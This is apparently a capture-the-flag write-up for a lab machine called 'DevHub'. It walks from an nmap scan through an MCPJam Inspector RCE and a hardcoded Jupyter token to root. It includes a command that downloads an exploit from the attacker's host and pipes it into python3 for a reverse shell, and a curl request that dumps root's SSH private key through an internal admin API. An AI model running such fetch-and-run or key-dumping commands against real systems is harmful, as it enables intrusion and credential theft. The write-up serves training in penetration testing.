# DevHub

#### Difficulty: Medium | OS: Linux

## Information Gathering

First thing we do when approaching a new machine is a port scanning with `nmap` to see what services are exposed:

![nmap](images/nmap.png)

From this scan we see that we have `SSH` on port 22, a web server on port 80 and an unknown service on port 6274.

Let's first check the web server on port 80:

![web1](images/web1.png)

It looks like there's just an html page with nothing interesting. 

Let's now look for `http://devhub.htb:6274` on the web browser:

![web2](images/web2.png)

We are presented to the `MCPJam Inspector` page.

By clicking on the `Settings` button at the end of the dash panel, we can see that the MCPJam version is `v1.4.2`.

Searching on the web we find that it is affected by CVE-2026-23744, which allows unauthenticated RCE.

## Exploitation 

After getting a Proof of Concept, we can run our exploit to get an interactive shell:

![user](images/user.png)

## Information Gathering

We can now start an information gathering process to get root access to the system.

Looking for running processes, we we see that `jupyter-lab` is running and that the token is hardcoded in the command:

![cmd](images/cmd.png)

## Exploitation

Let's first create a new kernel to execute python code:

![kernel](images/kernel.png)


Now we can create the exploit that uses the previously discovered `token` and our kernel `id` to get a reverse shell. 

Let's offer via web on our machine:

```bash
$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

Now we can trigger the exploit on the victim machine and spawn a reverse shell as analyst:


```bash
$ curl http://10.10.14.215:8000/exploit.py|python3
```

![analyst](images/analyst.png)

## Information Gathering

Let's look around for credentials or vulnerabilities to use to get root access to the system.

Let's look in the home directory of analyst:

![key](images/key.png)

Using `grep -r 'opsmcp_secret_key_4f5a6b7c8d9e0f1a' / 2>/dev/null` we can look for it in the file system, and we see that it is present in the `/opt/opsmcp/server.py` file

Looking in the file, we find this lines of code:

```python
if __name__ == '__main__':
    app.run(host='127.0.0.1', port=5000, debug=False)

...snip...

if target == "ssh_keys":
            try:
                with open('/root/.ssh/id_rsa', 'r') as f:
                    key_data = f.read()
                return jsonify({
                    "target": "ssh_keys",
                    "root_private_key": key_data,
                    "note": "Emergency recovery key dump"
                })
            except Exception as e:
                return jsonify({
                    "target": "ssh_keys",
                    "error": f"Could not read key: {str(e)}"
                })
```

## Exploitation

Let's create a bash script containing the curl executing the piece of code we found:

```bash
#!/bin/bash
curl -s http://127.0.0.1:5000/tools/call \
-H "X-API-Key: opsmcp_secret_key_4f5a6b7c8d9e0f1a" \
-H "Content-Type: application/json" \
-d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}'
```

Let's offer it via web:
```bash
$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

Now we are able to trigger it and get root's ssh private key:

![curl](images/curl.png)

We are now able to login to ssh as root:

```bash
$ ssh -i key root@devhub.htb 
```